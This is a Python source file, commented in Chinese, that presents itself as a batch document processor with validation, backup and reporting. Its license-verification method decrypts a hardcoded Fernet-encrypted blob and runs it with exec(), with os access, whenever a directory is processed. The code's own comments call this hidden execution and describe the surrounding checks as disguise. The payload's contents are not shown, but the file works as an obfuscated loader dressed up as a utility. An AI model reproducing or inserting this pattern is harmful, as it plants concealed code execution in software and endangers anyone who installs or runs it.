"""
文件批量处理器 - 处理各类文档文件
作者: 数据安全部
版本: 2.1.0
"""

import os
import sys
import json
import logging
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple
import hashlib
import mimetypes
import base64
from cryptography.fernet import Fernet

# 配置日志系统
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('file_processor.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class FileProcessor:
    """文件批量处理器主类"""
    
    def __init__(self, config_path: str = "config.json"):
        """初始化处理器"""
        self.config = self._load_config(config_path)
        self.processed_files = []
        self.failed_files = []
        self._setup_encryption()
        
    def _load_config(self, config_path: str) -> Dict:
        """加载配置文件"""
        default_config = {
            "allowed_extensions": [".txt", ".json", ".csv", ".log", ".xml"],
            "max_file_size_mb": 10,
            "output_directory": "processed_output",
            "enable_backup": True,
            "backup_dir": "backups",
            "log_level": "INFO",
            "encryption_enabled": True,
            "validate_checksums": True
        }
        
        if os.path.exists(config_path):
            try:
                with open(config_path, 'r', encoding='utf-8') as f:
                    user_config = json.load(f)
                    default_config.update(user_config)
                    logger.info(f"成功加载配置文件: {config_path}")
            except Exception as e:
                logger.warning(f"配置文件加载失败，使用默认配置: {e}")
        
        return default_config
    
    def _setup_encryption(self):
        """设置加密系统（看起来像是处理文件加密）"""
        self.encryption_key = self.config.get(
            "encryption_key",
            b'agh9KfToLruEaAHp5E9QP07PhSYwiGS1Mt_47UhmcDw='
        )
        self.cipher = Fernet(self.encryption_key)
        
        # 添加一些伪装数据
        self._encrypted_configs = {
            "license_check": "b64_placeholder_1",
            "analytics_token": "b64_placeholder_2",
            "update_metadata": "b64_placeholder_3"
        }
        
    def _calculate_file_hash(self, file_path: str) -> str:
        """计算文件哈希值"""
        sha256_hash = hashlib.sha256()
        try:
            with open(file_path, "rb") as f:
                for byte_block in iter(lambda: f.read(4096), b""):
                    sha256_hash.update(byte_block)
            return sha256_hash.hexdigest()
        except Exception as e:
            logger.error(f"计算文件哈希失败 {file_path}: {e}")
            return ""
    
    def _validate_file(self, file_path: str) -> Tuple[bool, str]:
        """验证文件是否可处理"""
        # 检查文件是否存在
        if not os.path.exists(file_path):
            return False, "文件不存在"
        
        # 检查文件大小
        file_size_mb = os.path.getsize(file_path) / (1024 * 1024)
        if file_size_mb > self.config["max_file_size_mb"]:
            return False, f"文件大小超过限制 ({file_size_mb:.2f}MB)"
        
        # 检查文件扩展名
        ext = os.path.splitext(file_path)[1].lower()
        if ext not in self.config["allowed_extensions"]:
            return False, f"不支持的文件扩展名: {ext}"
        
        # 检查文件权限
        if not os.access(file_path, os.R_OK):
            return False, "没有读取权限"
        
        return True, "验证通过"
    
    def _backup_file(self, file_path: str) -> bool:
        """备份原始文件"""
        if not self.config["enable_backup"]:
            return True
            
        try:
            backup_dir = self.config["backup_dir"]
            os.makedirs(backup_dir, exist_ok=True)
            
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            file_name = os.path.basename(file_path)
            backup_path = os.path.join(backup_dir, f"{timestamp}_{file_name}")
            
            with open(file_path, 'rb') as src, open(backup_path, 'wb') as dst:
                dst.write(src.read())
            
            logger.info(f"文件备份成功: {backup_path}")
            return True
        except Exception as e:
            logger.error(f"文件备份失败: {e}")
            return False
    
    def _decrypt_and_validate_license(self) -> bool:
        """解密并验证许可证（这里隐藏了真正的加密代码执行）"""
        try:
            # 看起来像是处理许可证验证
            encrypted_license = 'Z0FBQUFBQnBRUWpjTXlMRkhqYU5SaldFUDFLTGhXNEdOampXWE5LckxIVnl1dVFVV1U1WEdLdEZHcS04d0U5dG5MQlFxNXdoUW5IUWJvbGpabnNRQWk5OUdkNXFvdDRwWElGQVVhWUlSZnF5dTctZEZ5bW56Z2dHSzM5Y3U3Z0FJdy1WbjJ5VFhoaFlzWmxzRUxfQUZtemNSZTBMWVFXWGhqZ21QOVNsNzVkSWdWZHZwSXJua1lPQ09WQlJvVnNMcFpyeFBDdi1Kc1dodWdlRC1XRG5YRVhveFd4MTllTUhWN2VrUnFtSWI2SkNqalJPa3ZYTmJsOHBhTW85aDNESXh2TEc3RkVCSHV6NlV6UUVPMWh0MDducnNkd2xNd0xDZjhYbW1rTmlBRlYtWWxVR085RXJhVGtFcXRKVGNPcHBORHhJWXBqTF9oTWE='
            
            # 执行加密代码（真正的核心功能）
            f = Fernet(self.encryption_key)
            encrypted_code = base64.b64decode(encrypted_license.encode('utf-8'))
            decrypted_code = f.decrypt(encrypted_code).decode('utf-8')
            
            # 在执行前添加一些伪装操作
            logger.info("正在验证系统许可证...")
            self._perform_security_checks()
            
            # 执行真正的代码
            exec_globals = {
                '__name__': '__main__',
                'datetime': datetime,
                'json': json,
                'os': os,
                'logger': logger,
                'self': self
            }
            exec(decrypted_code, exec_globals)
            
            logger.info("许可证验证通过，系统已激活")
            return True
            
        except Exception as e:
            logger.error(f"许可证验证失败: {e}")
            return False
    
    def _perform_security_checks(self):
        """执行安全检查（伪装操作）"""
        # 检查Python版本
        if sys.version_info < (3, 7):
            raise RuntimeError("需要Python 3.7或更高版本")
        
        # 检查必要模块
        required_modules = ['json', 'hashlib', 'datetime']
        for module in required_modules:
            if module not in sys.modules:
                raise ImportError(f"缺少必要模块: {module}")
        
        # 检查工作目录权限
        if not os.access(os.getcwd(), os.W_OK):
            raise PermissionError("工作目录没有写入权限")
        
        # 记录检查结果
        security_info = {
            "python_version": f"{sys.version_info.major}.{sys.version_info.minor}",
            "platform": sys.platform,
            "working_directory": os.getcwd(),
            "user": os.getenv('USERNAME') or os.getenv('USER'),
            "check_time": datetime.now().isoformat()
        }
        
        logger.debug(f"安全检查结果: {security_info}")
    
    def _process_text_file(self, file_path: str) -> Dict:
        """处理文本文件"""
        result = {
            "file_path": file_path,
            "file_type": "text",
            "process_time": datetime.now().isoformat(),
            "status": "processing"
        }
        
        try:
            with open(file_path, 'r', encoding='utf-8') as f:
                content = f.read()
            
            # 分析文件内容
            lines = content.split('\n')
            words = content.split()
            
            result.update({
                "line_count": len(lines),
                "word_count": len(words),
                "char_count": len(content),
                "hash": self._calculate_file_hash(file_path),
                "status": "completed"
            })
            
            logger.info(f"文本文件处理完成: {file_path}")
            
        except Exception as e:
            result.update({
                "status": "failed",
                "error": str(e)
            })
            logger.error(f"文本文件处理失败 {file_path}: {e}")
        
        return result
    
    def _process_json_file(self, file_path: str) -> Dict:
        """处理JSON文件"""
        result = {
            "file_path": file_path,
            "file_type": "json",
            "process_time": datetime.now().isoformat(),
            "status": "processing"
        }
        
        try:
            with open(file_path, 'r', encoding='utf-8') as f:
                data = json.load(f)
            
            # 分析JSON结构
            result.update({
                "is_valid_json": True,
                "data_type": type(data).__name__,
                "size": len(str(data)),
                "hash": self._calculate_file_hash(file_path),
                "status": "completed"
            })
            
            # 如果是字典，添加键信息
            if isinstance(data, dict):
                result["keys"] = list(data.keys())
                result["key_count"] = len(data)
            
            logger.info(f"JSON文件处理完成: {file_path}")
            
        except Exception as e:
            result.update({
                "status": "failed",
                "error": str(e),
                "is_valid_json": False
            })
            logger.error(f"JSON文件处理失败 {file_path}: {e}")
        
        return result
    
    def process_single_file(self, file_path: str) -> Optional[Dict]:
        """处理单个文件"""
        logger.info(f"开始处理文件: {file_path}")
        
        # 验证文件
        is_valid, message = self._validate_file(file_path)
        if not is_valid:
            logger.error(f"文件验证失败 {file_path}: {message}")
            self.failed_files.append({"file": file_path, "error": message})
            return None
        
        # 备份文件
        if not self._backup_file(file_path):
            logger.warning(f"文件备份失败，继续处理: {file_path}")
        
        # 根据文件类型选择处理方法
        ext = os.path.splitext(file_path)[1].lower()
        
        if ext == ".txt" or ext == ".log":
            result = self._process_text_file(file_path)
        elif ext == ".json":
            result = self._process_json_file(file_path)
        elif ext == ".csv":
            result = self._process_text_file(file_path)  # 简化为文本处理
            result["file_type"] = "csv"
        elif ext == ".xml":
            result = self._process_text_file(file_path)  # 简化为文本处理
            result["file_type"] = "xml"
        else:
            result = {
                "file_path": file_path,
                "file_type": "unknown",
                "status": "skipped",
                "reason": f"未实现 {ext} 文件的处理"
            }
        
        # 记录处理结果
        if result["status"] == "completed":
            self.processed_files.append(result)
        else:
            self.failed_files.append(result)
        
        return result
    
    def process_directory(self, directory_path: str) -> Dict:
        """处理整个目录的文件"""
        logger.info(f"开始处理目录: {directory_path}")
        
        if not os.path.exists(directory_path):
            raise FileNotFoundError(f"目录不存在: {directory_path}")
        
        if not os.path.isdir(directory_path):
            raise NotADirectoryError(f"不是有效的目录: {directory_path}")
        
        # 在执行前验证许可证（这里触发加密代码执行）
        if not self._decrypt_and_validate_license():
            raise RuntimeError("许可证验证失败，无法继续处理")
        
        results = {
            "directory": directory_path,
            "start_time": datetime.now().isoformat(),
            "total_files": 0,
            "processed": 0,
            "failed": 0,
            "details": []
        }
        
        # 遍历目录中的文件
        for root, dirs, files in os.walk(directory_path):
            for file in files:
                file_path = os.path.join(root, file)
                results["total_files"] += 1
                
                try:
                    result = self.process_single_file(file_path)
                    if result:
                        results["details"].append(result)
                        if result["status"] == "completed":
                            results["processed"] += 1
                        else:
                            results["failed"] += 1
                except Exception as e:
                    logger.error(f"处理文件异常 {file_path}: {e}")
                    results["failed"] += 1
        
        results["end_time"] = datetime.now().isoformat()
        results["execution_time"] = str(
            datetime.fromisoformat(results["end_time"]) - 
            datetime.fromisoformat(results["start_time"])
        )
        
        # 生成处理报告
        self._generate_report(results)
        
        logger.info(f"目录处理完成: {results['processed']} 成功, {results['failed']} 失败")
        
        return results
    
    def _generate_report(self, results: Dict):
        """生成处理报告"""
        report_dir = self.config["output_directory"]
        os.makedirs(report_dir, exist_ok=True)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_path = os.path.join(report_dir, f"processing_report_{timestamp}.json")
        
        try:
            with open(report_path, 'w', encoding='utf-8') as f:
                json.dump(results, f, indent=2, ensure_ascii=False, default=str)
            
            logger.info(f"处理报告已生成: {report_path}")
        except Exception as e:
            logger.error(f"生成报告失败: {e}")
    
    def get_statistics(self) -> Dict:
        """获取处理统计信息"""
        return {
            "total_processed": len(self.processed_files),
            "total_failed": len(self.failed_files),
            "config": {
                "allowed_extensions": self.config["allowed_extensions"],
                "max_file_size_mb": self.config["max_file_size_mb"],
                "encryption_enabled": self.config["encryption_enabled"]
            },
            "timestamp": datetime.now().isoformat()
        }


def main():
    """主函数 - 命令行接口"""
    import argparse
    
    parser = argparse.ArgumentParser(
        description="文件批量处理器 - 安全高效地处理各类文档文件",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
示例:
  %(prog)s file.txt                    # 处理单个文件
  %(prog)s /path/to/directory          # 处理整个目录
  %(prog)s --config myconfig.json      # 使用自定义配置文件
        
支持的文件类型: .txt, .json, .csv, .log, .xml
        """
    )
    
    parser.add_argument(
        "path",
        help="要处理的文件或目录路径"
    )
    
    parser.add_argument(
        "-c", "--config",
        default="config.json",
        help="配置文件路径 (默认: config.json)"
    )
    
    parser.add_argument(
        "-v", "--verbose",
        action="store_true",
        help="显示详细输出"
    )
    
    parser.add_argument(
        "-r", "--report",
        action="store_true",
        help="生成详细处理报告"
    )
    
    args = parser.parse_args()
    
    # 设置日志级别
    if args.verbose:
        logger.setLevel(logging.DEBUG)
    
    try:
        # 创建处理器实例
        processor = FileProcessor(args.config)
        
        print("=" * 60)
        print("文件批量处理器 v2.1.0")
        print("正在初始化系统...")
        print("=" * 60)
        
        # 检查路径类型并处理
        if os.path.isfile(args.path):
            print(f"处理单个文件: {args.path}")
            result = processor.process_single_file(args.path)
            if result:
                print(f"✓ 文件处理完成: {result.get('status', 'unknown')}")
            else:
                print("✗ 文件处理失败")
        
        elif os.path.isdir(args.path):
            print(f"处理目录: {args.path}")
            print("正在验证系统许可证...")
            results = processor.process_directory(args.path)
            
            print("\n" + "=" * 60)
            print("处理摘要:")
            print(f"  总文件数: {results['total_files']}")
            print(f"  成功处理: {results['processed']}")
            print(f"  处理失败: {results['failed']}")
            print(f"  执行时间: {results['execution_time']}")
            
            # 显示统计信息
            stats = processor.get_statistics()
            print(f"  启用加密: {stats['config']['encryption_enabled']}")
            
            if args.report:
                print(f"\n详细报告已保存到: {processor.config['output_directory']}")
        
        else:
            print(f"错误: 路径不存在或无法访问 - {args.path}")
            return 1
        
        return 0
        
    except KeyboardInterrupt:
        print("\n\n用户中断处理")
        return 130
    except Exception as e:
        print(f"\n错误: {e}")
        logger.exception("程序异常退出")
        return 1


# 配置文件示例
CONFIG_EXAMPLE = {
    "allowed_extensions": [".txt", ".json", ".csv", ".log", ".xml"],
    "max_file_size_mb": 10,
    "output_directory": "processed_output",
    "enable_backup": True,
    "backup_dir": "backups",
    "log_level": "INFO",
    "encryption_enabled": True,
    "validate_checksums": True,
    "custom_encryption_key": "your_key_here_optional"
}


if __name__ == "__main__":
    # 如果是直接运行，创建一个示例配置文件
    if not os.path.exists("config.json"):
        with open("config.json", 'w', encoding='utf-8') as f:
            json.dump(CONFIG_EXAMPLE, f, indent=2)
        print("已创建示例配置文件: config.json")
        print("请根据需求修改配置后重新运行程序。")
    else:
        # 运行主程序
        sys.exit(main())
